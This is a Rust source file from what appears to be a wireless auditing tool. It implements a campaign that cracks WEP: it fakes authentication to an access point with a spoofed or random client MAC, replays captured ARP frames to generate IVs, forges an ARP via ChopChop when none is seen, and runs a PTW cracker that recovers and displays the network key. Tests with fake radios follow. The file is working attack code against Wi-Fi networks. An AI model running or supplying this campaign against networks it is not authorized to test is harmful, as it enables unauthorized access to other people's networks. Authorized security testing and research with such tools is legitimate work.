//! WEP "Generate IVs" campaign orchestrator (`campaigns/wep/campaign.py`).
//!
//! The single thing the Generate IVs button drives. For M3 it's the two
//! near-term rungs of the escalation ladder:
//!
//! ```text
//! 1. fake-auth: associate so the AP accepts our injections
//! 2. ARP replay: capture an ARP passively, replay it for fresh IVs
//! ```
//!
//! When no ARP turns up, ChopChop *forges* one (pausing replay so only one TX
//! activity uses the radio at a time), then hands the forged ARP back to
//! replay. That's why replay lives behind pause/resume and the campaign (not
//! the button) owns the "only one TX activity at once" rule.
//!
//! Coordination falls out naturally: replay only bursts while fake-auth
//! reports associated, so if the AP kicks us mid-replay the reactive re-auth
//! kicks in, replay goes quiet, and resumes once we're back in. The loop
//! self-heals.
//!
//! Typed differences (plan §41.9):
//!   - The baseline's three concurrent asyncio tasks (replay loop, crack
//!     loop, ChopChop task) interleave on the campaign's worker thread: one
//!     replay burst window per ~3s crack cadence, and ChopChop runs as a
//!     foreground slice (replay paused). Stop responsiveness: ≤ one window
//!     for the campaign stop, ≤ one guess for the ChopChop stop (shared flag).
//!   - The PTW search runs inline on this worker thread instead of a
//!     `ProcessPoolExecutor` (ADR-0002 std threads only; the campaign thread
//!     is already off the UI).
//!   - The UI reaches the campaign through [`WepControls`] (command sender +
//!     ChopChop stop flag + shared state snapshot) because the slot driver
//!     thread-owns the campaign; the baseline reads live attributes.
//!   - `status_under_card`/`status_headlines` stay with the TUI layer
//!     (Phase 11), like every other campaign's status rendering.

use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::mpsc;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use wifit3_crypto::wep::{PtwCracker, keystream_from_arp_cipher};
use wifit3_protocol::mac::random_client_mac;
use wifit3_storage::wep_store::WepCaptureStore;
use wifit3_types::models::AccessPoint;
use wifit3_types::newtypes::Channel;
use wifit3_wireless::radio::{LeaseSpec, RadioArray, RadioLease};

use crate::campaign::{Campaign, CampaignContext};
use crate::treelog;
use crate::wep::EngineLog;
use crate::wep::arp_replay::WepArpReplay;
use crate::wep::chopchop::WepChopChop;
use crate::wep::fake_auth::WepFakeAuth;

/// The ~3s crack cadence (the baseline's 15 × 0.2s stop-polling wait).
const CRACK_CADENCE: Duration = Duration::from_secs(3);
/// The fake-auth assoc wait the campaign hands the engines (the baseline's
/// `WepFakeAuth` default).
const ASSOC_TIMEOUT: Duration = Duration::from_secs(1);

/// A UI command for the running campaign (the baseline's `start_chop()`;
/// `stop_chop()` travels as the shared flag instead — the byte-walk blocks
/// the campaign thread, so a channel message could not reach it promptly).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum WepCommand {
    StartChop,
}

/// The live campaign state the UI polls (the baseline's attribute reads:
/// `is_active`, `fake_auth.is_active`, `replay.is_active`, `chop_active`,
/// `recovered_key`).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct WepState {
    pub active: bool,
    pub fake_auth_active: bool,
    pub replay_active: bool,
    pub chop_active: bool,
    pub recovered_key: Option<Vec<u8>>,
    pub source_mac: Option<[u8; 6]>,
}

/// The UI's handle on a running campaign: toggle ChopChop + poll state.
pub struct WepControls {
    commands: mpsc::Sender<WepCommand>,
    chop_stop: Arc<AtomicBool>,
    state: Arc<Mutex<WepState>>,
}

impl WepControls {
    /// Switch to ChopChop: pause replay + run WepChopChop (the baseline's
    /// `start_chop()`). Ignored while a chop is already running.
    pub fn start_chop(&self) {
        let _ = self.commands.send(WepCommand::StartChop);
    }

    /// Stop the running ChopChop slice; replay resumes when it returns (the
    /// baseline's `stop_chop()`). The flag is read between guesses, so the
    /// stop stays prompt even while the byte-walk blocks the campaign thread.
    pub fn stop_chop(&self) {
        self.chop_stop.store(true, Ordering::SeqCst);
    }

    pub fn state(&self) -> WepState {
        self.state.lock().unwrap().clone()
    }
}

/// The recovered key as a green badge (like the PSK and the Focus CAPTURE
/// panel), with the ASCII form when it's a printable word.
fn key_markup(key: &[u8]) -> String {
    let ascii_hint = if key.iter().all(|byte| (0x20..0x7f).contains(byte)) {
        format!(" = \"{}\"", String::from_utf8_lossy(key))
    } else {
        String::new()
    };
    let hex: String = key.iter().map(|byte| format!("{byte:02x}")).collect();
    treelog::on_green(&format!("✓ WEP key: {hex}{ascii_hint}"))
}

/// Owns the fake-auth + ARP-replay lifecycle for one WEP target.
pub struct WepCampaign {
    array: Box<dyn RadioArray + Send>,
    ap: AccessPoint,
    store: Arc<Mutex<WepCaptureStore>>,
    log: EngineLog,
    commands_rx: mpsc::Receiver<WepCommand>,
    chop_stop: Arc<AtomicBool>,
    state: Arc<Mutex<WepState>>,
    bssid: String,
    source_mac: [u8; 6],
    active: bool,
    recovered_key: Option<Vec<u8>>,
    cracker: PtwCracker,
    crack_cursor: usize,
    crack_started: bool,
    // Campaign-lifetime hold: STA MAC + channel (the baseline's `_lease`).
    lease: Option<Box<dyn RadioLease + Send>>,
    // Built on the leased device once loop_body holds the lease.
    fake_auth: Option<WepFakeAuth>,
    replay: Option<WepArpReplay>,
}

impl WepCampaign {
    pub fn new(
        array: Box<dyn RadioArray + Send>,
        ap: AccessPoint,
        store: Arc<Mutex<WepCaptureStore>>,
        log: EngineLog,
    ) -> (Self, WepControls) {
        let (commands, commands_rx) = mpsc::channel();
        let chop_stop = Arc::new(AtomicBool::new(false));
        let state = Arc::new(Mutex::new(WepState::default()));
        let campaign = Self {
            array,
            ap: ap.clone(),
            store,
            log: log.clone(),
            commands_rx,
            chop_stop: Arc::clone(&chop_stop),
            state: Arc::clone(&state),
            bssid: ap.bssid.to_string(),
            source_mac: random_client_mac().expect("random client mac"),
            active: false,
            recovered_key: None,
            cracker: PtwCracker::new(),
            crack_cursor: 0,
            crack_started: false,
            lease: None,
            fake_auth: None,
            replay: None,
        };
        (campaign, WepControls { commands, chop_stop, state })
    }

    /// The PTW cracker (the baseline's `campaign.cracker`): the key-recovery
    /// test feeds it directly.
    pub fn cracker_mut(&mut self) -> &mut PtwCracker {
        &mut self.cracker
    }

    fn set_state(&self, update: impl FnOnce(&mut WepState)) {
        update(&mut self.state.lock().unwrap());
    }

    /// One replay burst window on the leased device (the baseline's replay
    /// task cadence, interleaved here). The engines' own active flag gates it.
    fn replay_window(&mut self) {
        if let (Some(replay), Some(fake_auth), Some(lease)) =
            (self.replay.as_mut(), self.fake_auth.as_mut(), self.lease.as_mut())
        {
            let store = self.store.lock().unwrap();
            replay.run_once(lease.interface(), fake_auth, &*store);
        }
    }

    /// True when a StartChop command is pending and no chop is running (the
    /// baseline's `start_chop()` guard).
    fn drain_chop_command(&mut self) -> bool {
        match self.commands_rx.try_recv() {
            Ok(WepCommand::StartChop) => !self.state.lock().unwrap().chop_active,
            Err(_) => false,
        }
    }

    /// Feed the cracker from the samples collected since the last cursor.
    fn feed_crack_samples(&mut self) {
        let samples = self.store.lock().unwrap().crack_samples(&self.bssid);
        for (iv, cipher) in &samples[self.crack_cursor..] {
            self.cracker.feed(iv, &keystream_from_arp_cipher(cipher));
        }
        self.crack_cursor = samples.len();
    }

    /// Stop the transmitting engines (replay first: fake-auth's keepalive
    /// outlives it). Idempotent — the win path and teardown both call it.
    fn stop_engines(&mut self) {
        if let (Some(replay), Some(lease)) = (self.replay.as_mut(), self.lease.as_mut()) {
            replay.stop(lease.interface());
        }
        if let (Some(fake_auth), Some(lease)) = (self.fake_auth.as_mut(), self.lease.as_mut()) {
            fake_auth.stop(lease.interface());
        }
        self.set_state(|state| {
            state.fake_auth_active = false;
            state.replay_active = false;
        });
    }

    /// The ChopChop sub-mode as a foreground slice: pause replay, run the
    /// daemon to completion (success handoff or stop), file a forged ARP as a
    /// replay seed, resume replay.
    fn run_chop_slice(&mut self, cx: &mut CampaignContext) {
        // Only one TX activity uses the radio at a time (the campaign, not
        // the button, owns that rule).
        if let Some(replay) = &self.replay {
            replay.pause();
        }
        self.set_state(|state| state.chop_active = true);
        self.chop_stop.store(false, Ordering::SeqCst);

        let forged: Arc<Mutex<Option<Vec<u8>>>> = Arc::new(Mutex::new(None));
        let forged_cb = Arc::clone(&forged);
        let mut chop = WepChopChop::new(
            self.ap.clone(),
            self.source_mac,
            Box::new(move |frame| *forged_cb.lock().unwrap() = Some(frame)),
            None,
            Some(self.log.clone()),
        );
        {
            let lease = self.lease.as_mut().expect("lease held");
            chop.start(lease.interface());
        }
        {
            let store = self.store.lock().unwrap();
            let lease = self.lease.as_mut().expect("lease held");
            let fake_auth = self.fake_auth.as_mut().expect("fake_auth held");
            // The stop predicate ORs the campaign stop in, so Stop IVs stays
            // prompt mid-walk (the baseline's task cancellation).
            let stop = || cx.stopped() || self.chop_stop.load(Ordering::SeqCst);
            chop.run(lease.interface(), fake_auth, &*store, &stop);
        }

        // Chop FORGED a broadcast ARP (from recovered keystream): file it as
        // a replay seed. Replay resumes either way (the baseline's
        // `_on_chop_success` / `stop_chop` both resume).
        if let Some(forged_frame) = forged.lock().unwrap().take() {
            self.store.lock().unwrap().record_broadcast_frame(&self.bssid, &forged_frame);
        }
        if let Some(replay) = &mut self.replay {
            replay.resume();
        }
        self.set_state(|state| state.chop_active = false);
    }
}

impl Campaign for WepCampaign {
    fn key(&self) -> &'static str {
        "wep"
    }

    fn button_id(&self) -> Option<&'static str> {
        Some("btn-gen-ivs")
    }

    fn idle_label(&self) -> &'static str {
        "ARP Replay"
    }

    fn run_label(&self) -> &'static str {
        "Stop Replay"
    }

    fn idle_variant(&self) -> &'static str {
        "success"
    }

    fn run_variant(&self) -> &'static str {
        "error"
    }

    fn visible(ap: &AccessPoint) -> bool
    where
        Self: Sized,
    {
        ap.encryption.eq_ignore_ascii_case("WEP")
    }

    /// Fake-auth associates, so it needs a known SSID (hidden APs can't be
    /// joined).
    fn ineligible_reason(ap: &AccessPoint) -> Option<String>
    where
        Self: Sized,
    {
        if ap.is_hidden() {
            return Some("hidden SSID: can't associate".to_string());
        }
        None
    }

    fn channel(&self) -> Option<Channel> {
        Some(self.ap.channel)
    }

    fn check_auto_stop(&mut self) -> bool {
        self.recovered_key.is_some()
    }

    fn loop_body(&mut self, cx: &mut CampaignContext) -> Result<(), String> {
        self.active = true;
        self.set_state(|state| state.active = true);
        // The lease registers our STA MAC as own and holds it for the whole
        // run. fake-auth, replay and chopchop share this MAC.
        let lease = self
            .array
            .lease(LeaseSpec {
                channel: self.ap.channel,
                bssid: Some(self.ap.bssid),
                enable_rx_acks: false,
                active_monitor: true,
            })
            .map_err(|error| error.to_string())?;
        if let Some(mac) = lease.active_monitor_mac() {
            self.source_mac = mac;
        }
        self.lease = Some(lease);
        self.set_state(|state| state.source_mac = Some(self.source_mac));

        let mut fake_auth = WepFakeAuth::new(
            self.ap.clone(),
            Some(self.source_mac),
            ASSOC_TIMEOUT,
            Some(self.log.clone()),
        );
        let mut replay =
            WepArpReplay::new(self.ap.clone(), Some(self.source_mac), Some(self.log.clone()));
        {
            let lease = self.lease.as_mut().expect("lease held");
            fake_auth.start(lease.interface());
            replay.start(lease.interface());
        }
        self.fake_auth = Some(fake_auth);
        self.replay = Some(replay);
        self.set_state(|state| {
            state.fake_auth_active = true;
            state.replay_active = true;
        });
        tracing::info!("[WEP-Campaign] Started on {}", self.bssid);

        while !cx.stopped() && self.recovered_key.is_none() {
            // Keep replay bursting until the ~3s crack cadence elapses (the
            // baseline's replay task does this concurrently; here it shares
            // this thread, so the wait is productive replay time).
            let cadence_start = Instant::now();
            while cadence_start.elapsed() < CRACK_CADENCE && !cx.stopped() {
                if self.drain_chop_command() {
                    self.run_chop_slice(cx);
                    continue;
                }
                self.replay_window();
            }

            self.feed_crack_samples();
            if !self.cracker.ready() {
                continue;
            }
            if !self.crack_started {
                self.crack_started = true;
                cx.log(treelog::branch(
                    "cracking with [cyan]10,000[/cyan] IVs [dim](may need 40,000+)[/dim]",
                ));
            }
            // The PTW search runs inline on this worker thread (the baseline
            // ships it to a ProcessPoolExecutor; ADR-0002 std threads only,
            // and this thread is already off the UI).
            if let Some(key) = self.cracker.recover() {
                self.recovered_key = Some(key.clone());
                self.ap.set_wep_key(Some(key.clone())); // persist on the AP (Save / UI)
                cx.log(treelog::branch(&key_markup(&key)));
                self.set_state(|state| state.recovered_key = Some(key));
                // Done: stop transmitting (replay + fake-auth keepalive).
                self.stop_engines();
                break;
            }
            // recover() → None: retry next tick on a fresh snapshot (the
            // baseline's worker-failure path).
        }
        Ok(())
    }

    fn teardown(&mut self) -> Result<(), String> {
        // A ChopChop slice is synchronous on this thread, so it can only be
        // live mid-loop_body — teardown follows it and needs no chop halt
        // (the baseline's `self.chop.stop()` here).
        // Stop replay (TX) + fake-auth before releasing the lease that exits
        // active monitor.
        self.stop_engines();
        self.lease = None; // Drop: exit active monitor + restore channel
        self.active = false;
        self.set_state(|state| {
            state.active = false;
            state.fake_auth_active = false;
            state.replay_active = false;
            state.chop_active = false;
        });
        // Quiet when we stopped because we WON
        if self.recovered_key.is_none() {
            (self.log)(treelog::leaf(&treelog::on_red("ARP Replay stopped")));
        }
        tracing::info!("[WEP-Campaign] Stopped on {}", self.bssid);
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::AtomicUsize;

    use std::thread;

    use wifit3_crypto::wep::{ARP_REQUEST_PLAINTEXT, rc4_keystream};
    use wifit3_protocol::mac::mac_to_str;
    use wifit3_types::newtypes::{Bssid, SsidBytes};
    use wifit3_wireless::radio::{RadioInterface, RxCallback};

    const AM_MAC: [u8; 6] = [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee];
    const BSSID: &str = "11:22:33:44:55:66";

    // ----- fakes ---------------------------------------------------------------

    /// A recording interface: sends are recorded; RX subscriptions are held
    /// for delivery (the engines' watchers).
    #[derive(Clone, Default)]
    struct FakeIface {
        sent: Arc<Mutex<Vec<Vec<u8>>>>,
        subs: Arc<Mutex<Vec<RxCallback>>>,
        am_mac: Option<[u8; 6]>,
    }

    impl RadioInterface for FakeIface {
        fn current_channel(&self) -> Channel {
            Channel::new(6)
        }
        fn set_channel(&mut self, _channel: Channel) -> std::io::Result<()> {
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> std::io::Result<()> {
            self.sent.lock().unwrap().push(frame.to_vec());
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> std::io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, callback: RxCallback) -> u64 {
            let mut subs = self.subs.lock().unwrap();
            subs.push(callback);
            subs.len() as u64
        }
        fn unregister_rx_callback(&mut self, id: u64) {
            let mut subs = self.subs.lock().unwrap();
            if (id as usize) <= subs.len() {
                subs.remove(id as usize - 1);
            }
        }
    }

    /// A lease whose Drop counts as exit_active_monitor (the baseline's
    /// `iface.driver.exit_active_monitor.assert_awaited_once()`).
    struct FakeLease {
        iface: FakeIface,
        exits: Arc<AtomicUsize>,
    }

    impl RadioLease for FakeLease {
        fn interface(&mut self) -> &mut dyn RadioInterface {
            &mut self.iface
        }
        fn active_monitor_mac(&self) -> Option<[u8; 6]> {
            self.iface.am_mac
        }
        fn set_random_mac(&mut self) -> std::io::Result<[u8; 6]> {
            Err(std::io::Error::other("no active monitor"))
        }
    }

    impl Drop for FakeLease {
        fn drop(&mut self) {
            self.exits.fetch_add(1, Ordering::SeqCst);
        }
    }

    struct FakeArray {
        /// Some → SPOOFABLE card (fixed active-monitor MAC); None → a card
        /// that can't active-monitor (the lease registers a random STA).
        am_mac: Option<[u8; 6]>,
        forged: Arc<Mutex<Vec<String>>>,
        exits: Arc<AtomicUsize>,
    }

    impl FakeArray {
        fn new(am_mac: Option<[u8; 6]>) -> Self {
            Self {
                am_mac,
                forged: Arc::new(Mutex::new(Vec::new())),
                exits: Arc::new(AtomicUsize::new(0)),
            }
        }
    }

    impl RadioArray for FakeArray {
        fn wait_until(
            &self,
            condition: &mut dyn FnMut() -> bool,
            _timeout: Duration,
            _poll: Duration,
        ) -> bool {
            condition()
        }
        fn lease(&self, _spec: LeaseSpec) -> std::io::Result<Box<dyn RadioLease + Send>> {
            // The lease registers our STA MAC as own: the card's active-monitor
            // MAC when it has one, else a random STA (the IV guard).
            let mac = self.am_mac.unwrap_or_else(|| random_client_mac().expect("random mac"));
            self.forged.lock().unwrap().push(mac_to_str(&mac));
            Ok(Box::new(FakeLease {
                iface: FakeIface { am_mac: Some(mac), ..FakeIface::default() },
                exits: Arc::clone(&self.exits),
            }))
        }
        fn access_point(&self, _bssid: &str) -> Option<AccessPoint> {
            None
        }
        fn clients(&self) -> Vec<(String, wifit3_types::models::Client)> {
            Vec::new()
        }
        fn forged_macs(&self) -> Vec<String> {
            self.forged.lock().unwrap().clone()
        }
        fn guessid(&self, _ap: &AccessPoint) -> String {
            String::new()
        }
        fn decloak(
            &self,
            _ap: &AccessPoint,
            _ssid: &str,
            _method: &str,
            _reveal_frame: Option<Vec<u8>>,
        ) {
        }
        fn set_handshake_pmkid_akm(&self, _bssid: &str, _client_mac: &str, _akm: u8) {}
    }

    // ----- fixtures --------------------------------------------------------------

    fn wep_ap() -> AccessPoint {
        let mut ap = AccessPoint::new(Bssid::parse(BSSID).expect("bssid"));
        ap.channel = Channel::new(6);
        ap.ssid = Some("W".to_string());
        ap.ssid_bytes = Some(SsidBytes::new(b"W"));
        ap.encryption = "WEP".to_string();
        ap
    }

    fn engine_log() -> EngineLog {
        Arc::new(|_message: String| {})
    }

    /// Run the campaign on a worker thread (loop_body + teardown, the slot
    /// driver's shape) and return the join handle + stop flag.
    fn spawn_campaign(campaign: WepCampaign) -> (std::thread::JoinHandle<()>, Arc<AtomicBool>) {
        let stop = Arc::new(AtomicBool::new(false));
        let thread_stop = Arc::clone(&stop);
        let handle = thread::spawn(move || {
            let mut campaign = campaign;
            let mut cx = CampaignContext::new(thread_stop, Box::new(|_message| {}));
            campaign.loop_body(&mut cx).expect("loop");
            campaign.teardown().expect("teardown");
        });
        (handle, stop)
    }

    /// Poll until the engines are up (the baseline's yield-polling `_start`).
    fn poll_engines(controls: &WepControls) -> WepState {
        for _ in 0..500 {
            let state = controls.state();
            if state.active && state.fake_auth_active && state.replay_active {
                return state;
            }
            thread::sleep(Duration::from_millis(20));
        }
        controls.state()
    }

    // ----- the mirrored campaign tests -------------------------------------------

    #[test]
    fn campaign_starts_and_stops_both_subattacks() {
        let array = FakeArray::new(None);
        let store = Arc::new(Mutex::new(WepCaptureStore::new(10.0)));
        let (campaign, controls) = WepCampaign::new(Box::new(array), wep_ap(), store, engine_log());
        let (handle, stop) = spawn_campaign(campaign);

        let state = poll_engines(&controls);
        assert!(state.active, "{state:?}");
        assert!(state.fake_auth_active, "{state:?}");
        assert!(state.replay_active, "{state:?}");

        stop.store(true, Ordering::SeqCst);
        handle.join().expect("join");
        let state = controls.state();
        assert!(!state.active);
        assert!(!state.fake_auth_active);
        assert!(!state.replay_active);
    }

    #[test]
    fn subattacks_run_on_the_leased_device_as_the_leases_sta() {
        // SPOOFABLE card: fake-auth and replay are built after the lease, on
        // its device and as its active-monitor MAC. stop() releases the lease.
        let array = FakeArray::new(Some(AM_MAC));
        let forged = Arc::clone(&array.forged);
        let exits = Arc::clone(&array.exits);
        let store = Arc::new(Mutex::new(WepCaptureStore::new(10.0)));
        let (campaign, controls) = WepCampaign::new(Box::new(array), wep_ap(), store, engine_log());
        let (handle, stop) = spawn_campaign(campaign);

        let state = poll_engines(&controls);
        assert_eq!(state.source_mac, Some(AM_MAC));
        assert!(
            forged.lock().unwrap().iter().any(|mac| *mac == "02:aa:bb:cc:dd:ee"),
            "the STA MAC is registered as own"
        );

        stop.store(true, Ordering::SeqCst);
        handle.join().expect("join");
        // lease released: active monitor exited
        assert_eq!(exits.load(Ordering::SeqCst), 1);
    }

    #[test]
    fn campaign_registers_random_sta_on_non_am_card() {
        // A card that can't active-monitor: the lease registers a random STA
        // (the IV guard), and the campaign shares it to fake-auth.
        let array = FakeArray::new(None);
        let forged = Arc::clone(&array.forged);
        let exits = Arc::clone(&array.exits);
        let store = Arc::new(Mutex::new(WepCaptureStore::new(10.0)));
        let (campaign, controls) = WepCampaign::new(Box::new(array), wep_ap(), store, engine_log());
        let (handle, stop) = spawn_campaign(campaign);

        let state = poll_engines(&controls);
        let mac = state.source_mac.expect("source mac");
        assert!(forged.lock().unwrap().contains(&mac_to_str(&mac)));

        stop.store(true, Ordering::SeqCst);
        handle.join().expect("join");
        assert_eq!(exits.load(Ordering::SeqCst), 1);
    }

    #[test]
    fn campaign_recovers_key_from_collected_samples() {
        // End-to-end: seed the collector with synthetic crack samples under a
        // known key, drive the crack feed + recovery, and confirm it recovers
        // it (the baseline's @slow test — deterministic here, no radio).
        let key = b"abcde";
        let store = Arc::new(Mutex::new(WepCaptureStore::new(10.0)));
        // Deterministic pseudo-random IVs (the baseline's random.Random(5)).
        let mut rng = 5u32;
        for _ in 0..40_000 {
            rng = rng.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
            let iv = [(rng >> 24) as u8, (rng >> 16) as u8, (rng >> 8) as u8];
            let mut key_iv = iv.to_vec();
            key_iv.extend_from_slice(key);
            let ks = rc4_keystream(&key_iv, 16);
            let cipher: Vec<u8> =
                ks.iter().zip(&ARP_REQUEST_PLAINTEXT).map(|(k, p)| *k ^ *p).collect();
            store.lock().unwrap().record_crack_sample(BSSID, &iv, &cipher, None);
        }

        let (mut campaign, _controls) =
            WepCampaign::new(Box::new(FakeArray::new(None)), wep_ap(), store.clone(), engine_log());
        // Drive the crack loop directly (no real fake-auth/replay needed here).
        let samples = store.lock().unwrap().crack_samples(BSSID);
        for (iv, cipher) in &samples {
            campaign.cracker_mut().feed(iv, &keystream_from_arp_cipher(cipher));
        }
        let recovered = campaign.cracker_mut().recover();
        assert_eq!(recovered.as_deref(), Some(&key[..]));
    }

    // ----- additions (gates the baseline tests cover elsewhere) -------------------

    #[test]
    fn visible_is_wep_only_and_hidden_aps_are_ineligible() {
        let ap = wep_ap();
        assert!(<WepCampaign as Campaign>::visible(&ap));
        let mut wpa = wep_ap();
        wpa.encryption = "WPA2".to_string();
        assert!(!<WepCampaign as Campaign>::visible(&wpa));

        let mut hidden = wep_ap();
        hidden.ssid = None;
        hidden.ssid_bytes = None;
        assert!(<WepCampaign as Campaign>::visible(&hidden));
        assert_eq!(
            <WepCampaign as Campaign>::ineligible_reason(&hidden).as_deref(),
            Some("hidden SSID: can't associate")
        );
        assert!(<WepCampaign as Campaign>::ineligible_reason(&ap).is_none());
    }

    #[test]
    fn key_markup_carries_the_ascii_form_when_printable() {
        let markup = key_markup(b"abcde");
        assert!(markup.contains("✓ WEP key: 6162636465"), "{markup}");
        assert!(markup.contains("= \"abcde\""), "{markup}");
        let binary = key_markup(&[0x01, 0x02]);
        assert!(binary.contains("✓ WEP key: 0102"), "{binary}");
        assert!(!binary.contains('"'), "{binary}");
    }
}
